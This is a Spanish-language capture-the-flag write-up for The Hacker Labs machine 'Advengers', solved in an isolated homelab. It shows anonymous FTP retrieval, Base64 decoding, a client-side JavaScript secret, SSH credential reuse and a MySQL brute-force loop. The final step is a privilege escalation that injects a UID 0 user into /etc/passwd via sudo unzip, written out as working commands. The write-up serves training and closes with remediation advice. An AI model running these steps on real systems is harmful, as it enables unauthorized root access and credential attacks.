# Advengers — The Hacker Labs

> **Linux (Ubuntu 22.04) · Dificultad: Principiante**
> Técnicas: FTP anónimo (modo activo) · Base64 anidado · secreto en JS client-side · reutilización de credenciales · brute MySQL (`caching_sha2`) · credenciales en BD · **GTFOBins `sudo unzip` → escritura arbitraria → root**

Máquina resuelta en homelab VMware aislado. Este write-up **no contiene flags** y omite el valor exacto de las contraseñas: prioriza el *porqué* de cada fase y, sobre todo, muestra **enfoques alternativos** a los que suele usar la mayoría.

---

## 0. Resumen

Un servidor con FTP anónimo, web estática y MySQL expuesto. Las pistas están **encadenadas y referenciadas entre sí** (muy del estilo THL): una cadena Base64 anidada en la web revela una palabra, esa palabra desbloquea un "buscador" que valida en el navegador, y de ahí sale el primer usuario. Dentro, un laberinto de directorios-señuelo esconde pistas reales que terminan en un salto lateral vía MySQL. La escalada final: un usuario con `sudo NOPASSWD` sobre `bash` **y** sobre `unzip` — y aquí tomo el camino que casi nadie documenta.

```
Recon → FTP anón (zip + flag) → Base64 ×3 en /mysql/ → palabra-pista
   → /webs/secret.html (JS client-side) → usuario web
   → SSH (credencial reutilizada) → laberinto de pistas
   → brute MySQL → credencial de otro usuario → su
   → sudo -l: bash + unzip NOPASSWD
   → ABUSO DE unzip (no de bash) → /etc/passwd → ROOT
```

Lo didáctico es doble: **(a)** cómo las pistas se referencian entre sí (una contraseña suelta encaja en el candado que dejaste pendiente), y **(b)** que `unzip` con `sudo` es un **primitivo de escritura de archivos como root**, tan letal como un `sudo bash` pero mucho más instructivo.

> 🧭 **Enfoque alternativo (resumen):** la mayoría decodifica Base64 en webs online, abre el zip con una pista del servidor, brutea MySQL con `hydra` y escala con `sudo bash`. Aquí todo se hace por **CLI**: `base64 -d` encadenado, `zip2john`/`john`, un **bucle con el cliente `mysql` nativo**, y privesc por **`sudo unzip`**.

---

## 1. Reconocimiento

```bash
sudo nmap -p- --open -sS --min-rate 5000 -n -Pn 192.168.20.134 -oG scans/01-allports.gnmap
sudo nmap -sVC -p21,22,80,3306 192.168.20.134 -oN scans/02-services.txt
```

```
21/tcp   open  ftp     vsftpd 3.0.5        (anonymous login allowed)
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp   open  http    Apache 2.4.52       (robots: /webs/ /mysql/)
3306/tcp open  mysql   MySQL 8.0.x         (caching_sha2_password)
```

Cuatro superficies. FTP anónimo = archivos gratis. 80 con `robots.txt` que "prohíbe" `/webs/` y `/mysql/` → justo lo que quiero mirar. 3306 expuesto: si consigo credenciales, entro directo a la BD desde Kali.

> 💡 **Lección:** `robots.txt` es un mapa de tesoros, no una prohibición. Los `Disallow` apuntan a lo que el autor quiere ocultar.

---

## 2. FTP: el detalle del modo activo

Login anónimo OK, pero el listado falla (`550`) y la descarga también… hasta entender **por qué**:

```bash
ftp -p anonymous@192.168.20.134    # PASV refused
# y en activo: "Accept timeout" / 425 Failed to establish connection
```

El servidor tiene **PASV deshabilitado** (solo modo activo), y en FTP activo es **el servidor quien abre la conexión de datos de vuelta hacia el cliente**. Mi propio `ufw` (política `INPUT DROP`) descartaba esa conexión entrante:

```bash
sudo ufw status            # active, INPUT DROP
sudo ufw allow from 192.168.20.134
curl -4 --ftp-port - -u 'anonymous:' "ftp://192.168.20.134/credential_mysql.txt.zip" -o credential_mysql.txt.zip
```

> 💡 **Lección poco documentada:** en FTP **activo**, tu propio firewall es parte de la ecuación. Si las descargas cuelgan en 0 bytes y el control funciona, sospecha del `ufw`/`iptables` local, no del servidor.

Botín: un `FLAG.txt` y un `credential_mysql.txt.zip` protegido con contraseña.

### ◆ Enfoque alternativo — romper el ZIP con `zip2john`

En vez de buscar la "pista" del zip en el servidor, intento crackearlo de verdad:

```bash
zip2john credential_mysql.txt.zip > zip.hash
john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Resultado honesto: **no cae con rockyou** (la contraseña es personalizada, no de diccionario). Lección: no todo se crackea offline; cuando falla, la pista está en otro lado. El zip resultó ser un objetivo **secundario** (solo contiene una pista de MySQL), así que lo aparco y sigo por la web — que es el camino real al foothold.

---

## 3. Web: Base64 anidado y secreto en el cliente

En `/mysql/` el `Options Indexes` está activo → listado de directorios. Dentro, `database.html` esconde una cadena larga:

```bash
curl -s http://192.168.20.134/mysql/database.html | grep -oE '[A-Za-z0-9+/=]{20,}'
# V201V2JHTnVjR2haYmtveFpFZEZQUT09
```

### ◆ Enfoque alternativo — decodificar por CLI (sin webs online)

La cadena está codificada **tres veces**. En vez de pegarla en base64decode.org, la "pelo" por consola:

```bash
echo 'V201V2JHTnVjR2haYmtveFpFZEZQUT09' | base64 -d | base64 -d | base64 -d
# → una palabra-pista (omito el valor por anti-spoiler)
```

Esa palabra alimenta el "buscador" de `/webs/secret.html`. Al leer su JavaScript:

```bash
curl -s http://192.168.20.134/javaScript/search.js
```

```js
if (searchTerm === "<palabra>") {
    searchResults.innerHTML = "<p>¡Has encontrado a Hulk!</p>";
}
```

La validación es **100% del lado del cliente** → el "secreto" (el usuario `hulk`) está hardcodeado en el JS. No hace falta ni abrir el navegador.

> 💡 **Lección:** cuando una web "valida" algo con JavaScript, tú tienes todo el código. Lee el `<script>` y vas directo al secreto, entendiendo *por qué* funciona. Secretos/lógica en el cliente = mala práctica explotable.

---

## 4. Acceso inicial y el laberinto

La palabra-pista resulta ser también la contraseña de `hulk` (reutilización web → SSH):

```bash
ssh hulk@192.168.20.134
```

El home de `hulk` es un **laberinto de directorios-señuelo** (`no/`, `nothing/`, `NO_FLAG.txt`, `posibiliti/`…). Entre el ruido, archivos reales:

```bash
ls -laR db mysql wait .passwd
```

- `.passwd/README.txt` → *"hay un usuario que puede `sudo /usr/bin/bash` para correr ese .sh sin passwd"* → me dice **a dónde voy** (un usuario con sudo).
- `.passwd/escalate_privileges.sh` con permisos `---x--x--x` (ejecutable, no legible).
- `wait/decrypt.txt` → una contraseña suelta "para descifrar algún archivo, adivina cuál".
- `user.txt` → **señuelo con pista**: *"la flag está en este directorio, busca con cuidado"*. La flag de usuario real es un hash **oculto** en el árbol, no en ese archivo.

> 💡 **Lección (enumera, no asumas):** `user.txt` visible era un cebo. El hash real se caza por **contenido**, no por nombre:
> ```bash
> grep -rsoE '[0-9a-f]{32}' /home/hulk 2>/dev/null
> ```

---

## 5. Movimiento lateral vía MySQL

El `credential_mysql.txt` (del zip) y el contexto apuntan a que la contraseña MySQL de `hulk` es `<palabra-pista>` + un sufijo numérico.

### ◆ Enfoque alternativo — brute con el cliente `mysql` nativo (no `hydra`)

MySQL 8 usa `caching_sha2_password`, con el que el NSE `mysql-brute` de nmap suele dar falsos negativos. Monto un bucle con el cliente real y `--skip-ssl` (para esquivar el `ERROR 2026` del certificado autofirmado):

```bash
seq -w 0 3000 | sed 's/^/PALABRA/' > dicc-mysql.txt
while read p; do
  mysql --skip-ssl -h 192.168.20.134 -u hulk -p"$p" -e "SELECT 1;" >/dev/null 2>&1 \
    && { echo "[+] $p"; break; }
done < dicc-mysql.txt
```

Con acceso a la BD, enumero y encuentro el tesoro:

```bash
mysql --skip-ssl -h 192.168.20.134 -u hulk -p'<pass>' -e "select * from users;" no_db
```

```
id  user    password
1   stif    ********        ← el usuario con sudo
2   hulk    ********
...
```

Una tabla `passwords` trae un Base64 etiquetado *"desencripta para ser root ;)"* — puro **troll** (decodificado: *"¿Te crees que sería tan fácil? JAJAJA"*). Señuelo descartado.

> 💡 **Lección:** antes de pelearte con `nmap --script mysql-brute` en MySQL 8, un bucle con el cliente nativo es más fiable. Y `caching_sha2_password` + certificado autofirmado = acuérdate de `--skip-ssl`.

Con la credencial de `stif` doy el salto:

```bash
su stif
sudo -l
```

```
(ALL : ALL) NOPASSWD: /usr/bin/bash
(ALL : ALL) NOPASSWD: /usr/bin/unzip
```

---

## 6. Escalada a root — abusando de `sudo unzip`

El camino fácil (y el del 90% de los write-ups) es `sudo /usr/bin/bash` → root instantáneo. Para aprender algo más, **ignoro `bash` y exploto `unzip`**.

**Idea:** `unzip` ejecutado como root puede **escribir archivos en cualquier ruta**. Un primitivo de escritura arbitraria como root = root. Fabrico un ZIP que, al extraerse sobre `/`, inyecte un usuario **UID 0** en `/etc/passwd`:

```bash
cp /etc/passwd /tmp/passwd.bak                 # backup SIEMPRE
mkdir -p /tmp/x/etc
cp /etc/passwd /tmp/x/etc/passwd               # parto del real (no rompo nada)
HASH=$(openssl passwd -1 toor)
echo "r00t:$HASH:0:0:root:/root:/bin/bash" >> /tmp/x/etc/passwd

cd /tmp/x && zip -r /tmp/p.zip etc
sudo /usr/bin/unzip -o /tmp/p.zip -d /         # unzip COMO ROOT sobrescribe /etc/passwd
su r00t                                        # password: toor
id                                             # uid=0(root)
```

```
root@TheHackersLabs-Avengers:~# id
uid=0(root) gid=0(root) groups=0(root)
```

**Root sin usar `sudo bash` en ningún momento.** Limpieza obligatoria:

```bash
cp /tmp/passwd.bak /etc/passwd
rm -rf /tmp/x /tmp/p.zip /tmp/passwd.bak
```

> 💡 **Lección (GTFOBins):** nunca des `sudo` a binarios que escriben archivos (`unzip`, `tar`, `cp`, `tee`, `dd`…). Cualquiera de ellos = root. El `sudo /usr/bin/bash` de esta máquina es igual de catastrófico; `unzip` solo lo hace más sutil. Consulta siempre [GTFOBins](https://gtfobins.github.io/) ante un `sudo -l`.

---

## 7. Observaciones y recomendaciones

| Hallazgo | Severidad | Remediación |
|---|---|---|
| FTP anónimo expone credenciales | Alta | Deshabilitar `anonymous`; no publicar secretos por FTP |
| Secreto/lógica en JS del cliente + Base64 reversible | Media | Validar en servidor; Base64 **no** es cifrado |
| Reutilización de credenciales (web → SSH) | Alta | Contraseñas únicas por servicio; MFA |
| MySQL expuesto + password débil/pista en texto | Media | 3306 solo en localhost; política de contraseñas |
| Credenciales en claro en la BD | Alta | Nunca almacenar secretos en texto plano |
| **`sudo NOPASSWD` sobre `bash` y `unzip`** | **Crítica** | Eliminar la regla; principio de mínimo privilegio; revisar GTFOBins |

**Reflexión:** la máquina premia *enumerar cada directorio y leer cada archivo*. Las pistas se referencian entre sí, y los señuelos (`no_flag`, `nothing`, "fake password") buscan hacerte perder tiempo. La disciplina de documentar lo que ves —y descartar lo que es troll— es lo que ordena el caos.

---

## 8. Flags (difuminadas)

> 🔒 Difuminadas a propósito (solo primeros/últimos caracteres). **No** las publico completas para no estropear el reto — están aquí solo como constancia de resolución. Haz clic para desplegar.

<details>
<summary>Mostrar flags (parciales)</summary>

| Objetivo | Valor (difuminado) |
|---|---|
| **User flag** | `31c························c32` |
| **Root flag** | `658························825` |
| **Progreso** | 9/9 flags · privesc por `sudo unzip` |

</details>

<details>
<summary>Ver contenido de las 9 flags (ruta + mensaje) — 130 pts</summary>

> Todas comparten el mismo banner ASCII (omitido). El código de finalización de la 9/9 se omite a propósito.

| # | Ruta en el sistema | Pts | Mensaje |
|---|---|---|---|
| 1/9 | `/var/www/html/flags/FLAG.txt` | 10 | "This is just the beginning hehe" |
| 2/9 | `/var/www/html/mysql/FLAG.txt` | 10 | "KEEP LIKE THIS ;D" |
| 3/9 | `/ftp/FLAG.txt` | 10 | "we should secure this FTP more..." |
| 4/9 | MySQL · `db_flag.flag` | 10 | "keep looking, you are getting closer to the end..." |
| 5/9 | `/home/hulk/db/no_flag/flag/FLAG.txt` | 10 | "hidden among many directories, how clever..." |
| 6/9 | `/home/stif/flag/FLAG.txt.zip` (pass de `game.py`) | 10 | "well well, you are advancing little by little..." |
| 7/9 | `/home/antman/flag/FLAG.txt` | 20 | "you managed to escalate privileges..." |
| 8/9 | `/home/.thanos/FLAG.txt` | 20 | "1 step away from getting all the flags..." |
| 9/9 | `/root/FLAG.txt` | 30 | "VERY GOOD, you did it... Code: *[omitido]*" |

</details>

---

*Resuelto en homelab propio y autorizado. Material educativo. Flags difuminadas y contraseñas omitidas para no estropear el reto. — leinadfh*
